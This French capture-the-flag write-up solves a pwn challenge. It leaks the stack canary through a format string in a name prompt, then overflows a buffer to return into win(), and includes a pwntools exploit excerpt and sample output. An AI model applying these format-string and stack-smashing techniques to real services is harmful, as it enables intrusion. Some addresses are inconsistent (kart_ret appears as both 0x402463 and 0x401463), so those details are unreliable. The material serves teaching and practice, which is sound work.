# Write-up — ret2kart

> Solution complète. À ne lire qu'après avoir essayé.
> Indices progressifs : [`../docs/05-hints.md`](../docs/05-hints.md).

## 0. TL;DR

```sh
make
./solve.sh
# [*] win      = 0x401df0
# [*] kart_ret = 0x401463
# [*] scanning %6$p .. %80$p
# [+] flag (canary slot %13$p): GCDxGLORY{c4n4ry_l34k_t0_r3t2w1n}
```

Chaîne :

```
"A"*32 + p64(canary) + p64(0) + p64(kart_ret) + p64(win)
```

## 1. Reconnaissance

```console
$ file build/ret2kart
build/ret2kart: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
statically linked? no, dynamically linked, ... not stripped
```

Protections :

```console
$ readelf -h build/ret2kart | grep Type
  Type:                              EXEC (Executable file)

$ readelf -lW build/ret2kart | grep GNU_RELRO
  GNU_RELRO ...

$ nm -n build/ret2kart | grep -E ' win$| kart_ret$'
0000000000401df0 T win
0000000000402463 T kart_ret
```

* `Type: EXEC` : non-PIE, adresses fixes.
* Full RELRO : la GOT est en lecture seule, mais on n'en a pas besoin.
* Canary : oui (`-fstack-protector-strong`).
* NX : oui, pas de shellcode.
* CET : désactivé, `ret` vers `win` autorisé.

`win()` n'est appelée nulle part ; c'est la cible évidente.

## 2. Le format string

Le power-up `4` demande un nom puis fait `printf(name)` :

```
> 4
[!] Enter name for your Power-Up: %13$p
[!] You start the race with: 0xca00cee7dcbf5300
```

On scanne les slots :

```python
for slot in range(6, 81):
    value = leak(f"%{slot}$p")
    if looks_like_canary(value):
        print(slot, hex(value))
```

Avec la build de référence, `%13$p` donne le canary. Le filtre :

```python
value & 0xFF == 0          # octet bas NUL
value >> 48 != 0           # pas un pointeur 0x00007f...
value >= 0x1000000000000   # assez grand
```

Pourquoi le canary est-il là ? Dans `custom()`, le buffer `name` est en
`rbp-0x40` et le canary en `rbp-0x20`. `printf` lit ses arguments de pile
à partir de `rbp-0x58` ; `%6$p` correspond à `rbp-0x58`, donc
`%13$p = rbp-0x20 = canary`.

Ce calcul dépend du compilateur : l'exploit ne le suppose pas.

## 3. Le flux de jeu

Après le nom, sept tours :

```
[!] Warning! LEFT turn ahead:
```

On répond `L` ou `R` selon le mot affiché. Puis :

```
[!] You are second! Take the shortcut? (y/n)
```

On répond `y`, et le programme demande :

```
[*] Please tell us a few things about your race:
```

## 4. Le payload

`src/vuln.S` :

```
buf        rbp-0x28
canary     rbp-0x08    -> +0x20 depuis buf
saved rbp  rbp+0x00    -> +0x28
return     rbp+0x08    -> +0x30
```

Payload :

```
0x00  "A" * 0x20
0x20  p64(canary)
0x28  p64(0)
0x30  p64(kart_ret)
0x38  p64(win)
```

`kart_ret` est un `ret` nu. Sans lui, `win` entre avec `rsp % 16 == 0`
alors que l'ABI attend `8`, et un `movaps` peut lever `SIGSEGV`.

## 5. Pourquoi la même connexion ?

Le service distant :

```
socat TCP-LISTEN:1337,reuseaddr,fork EXEC:/app/run.sh
```

`fork` + `exec` crée un processus par connexion. Le canary est initialisé
par glibc au démarrage à partir de `AT_RANDOM` : il change donc d'une
connexion à l'autre.

L'exploit doit lire le canary, jouer la course et envoyer le payload sur
la même socket. La fonction `attempt()` de `exploit/exploit.py` fait
exactement cela ; le scan préalable n'ouvre que des connexions jetables
pour identifier le slot.

## 6. Exploit complet (extrait)

```python
def build_payload(canary, win, ret):
    return (b"A" * 0x20
            + p64(canary)
            + p64(0)
            + p64(ret)
            + p64(win))

tube.recvuntil(b"> ")
tube.sendall(b"4\n")
tube.recvuntil(b"Power-Up: ")
tube.sendall(f"%{slot}$p\n".encode())
tube.recvuntil(b"with: ")
canary = int(tube.recvuntil(b"\n").strip(), 16)

for _ in range(7):
    prompt = tube.recvuntil(b"turn ahead: ")
    answer = b"L" if b"LEFT" in prompt else b"R"
    tube.sendall(answer + b"\n")
    tube.recvuntil(b"Nice!")

tube.recvuntil(b"(y/n) ")
tube.sendall(b"y\n")
tube.recvuntil(b"race: ")
tube.sendall(build_payload(canary, win, kart_ret))
print(tube.recv_all())
```

## 7. Sortie attendue

```console
$ python3 exploit/exploit.py --local --verbose
[*] win      = 0x401df0
[*] kart_ret = 0x401463
[*] scanning %6$p .. %80$p
[*] %6$p -> 0x0000000000000000
[*] %7$p -> 0x00007ffd2a1b3c40
...
[*] %13$p -> 0xca00cee7dcbf5300 (trying)
[+] flag (canary slot %13$p): GCDxGLORY{c4n4ry_l34k_t0_r3t2w1n}
```

## 8. Comparaison avec la référence

| Étape | Super Jumpio Kart | ret2kart |
| --- | --- | --- |
| Fuite canary | `%9$p` | `%N$p`, N découvert |
| Fuite libc | `%19$p` | inutile |
| Fuite PIE | `%15$p` | inutile |
| Cible | `system("/bin/sh")` | `win()` |
| Chaîne | `pop rdi; ret` + `/bin/sh` | `kart_ret` + `win` |
| Alignement | `ret` de la libc | gadget `kart_ret` du binaire |

Le reste — menu, format string, sept virages, `read(0x88)` — est
volontairement identique.

## 9. Dépannage

* **`*** stack smashing detected ***`** : canary faux. Vérifiez que la
  fuite et le payload utilisent la même connexion.
* **`SIGSEGV` dans `win`** : `kart_ret` oublié.
* **`SIGSEGV` à une adresse étrange** : `nm` a changé après une
  reconstruction ; relancez `make` (et donc `gen_offsets.py`) ou passez
  `--win`/`--ret`.
* **Pas de flag** : `win` lit `flag.txt` relativement au répertoire
  courant. En local, lancez depuis la racine du dépôt ; en conteneur,
  `run.sh` fait `cd /app`.
